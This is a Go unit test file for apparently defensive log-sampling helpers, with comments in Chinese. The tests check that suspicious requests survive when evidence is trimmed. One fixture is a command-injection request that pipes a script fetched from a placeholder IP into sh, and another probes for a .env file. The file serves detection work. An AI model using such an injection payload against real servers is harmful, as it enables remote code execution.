package containment

import (
	"fmt"
	"math"
	"slices"
	"testing"
	"time"
)

// 载荷夹在无害请求中间也留得住
func TestPickSamples(t *testing.T) {
	payload := "GET /?x=$(curl http://203.0.113.9/a.sh|sh)"
	got := pickSamples([]string{"GET /1", "GET /2", "GET /3", "GET /4", payload, "GET /5", "GET /6"})
	if len(got) != maxFactSamples || !slices.Contains(got, payload) || got[0] != "GET /1" || got[len(got)-1] != "GET /6" {
		t.Fatal(got)
	}
}

func TestPickEndsAndAddSat(t *testing.T) {
	all := []string{"p0", "p1", "p2", "p3", "p4", "p5", "p6", "p7", "p8", "p9", "p10", "p11", "p12"}
	got, omitted := pickEnds(all, 10)
	if omitted != 3 || !slices.Equal(got, []string{"p0", "p1", "p2", "p3", "p4", "p8", "p9", "p10", "p11", "p12"}) {
		t.Fatalf("pickEnds 不对：got=%v omitted=%d", got, omitted)
	}
	short, omitted := pickEnds(all[:3], 10)
	if omitted != 0 || !slices.Equal(short, all[:3]) {
		t.Fatalf("短列表不应裁剪：got=%v omitted=%d", short, omitted)
	}
	if addSat(math.MaxInt-5, 10) != math.MaxInt || addSat(3, -1) != 3 || addSat(3, 4) != 7 {
		t.Fatalf("addSat 不对")
	}
}

// 补查的后续事件晚于首条，不能占掉「最早」的名额
func TestNewestFirstKeepsEarliestEvidence(t *testing.T) {
	base := time.Now()
	var list []seenText
	addSeen(&list, "GET /late", base.Add(time.Hour))
	addSeen(&list, "GET /.env", base)
	for i := range 12 {
		addSeen(&list, fmt.Sprintf("GET /page%d", i), base.Add(time.Duration(i+1)*time.Minute))
	}
	got, omitted := pickEnds(newestFirst(list), maxFactPaths)
	if omitted != 4 || got[0] != "GET /late" || got[len(got)-1] != "GET /.env" {
		t.Fatalf("最早的敏感路径被挤掉：%v（省略 %d）", got, omitted)
	}
}
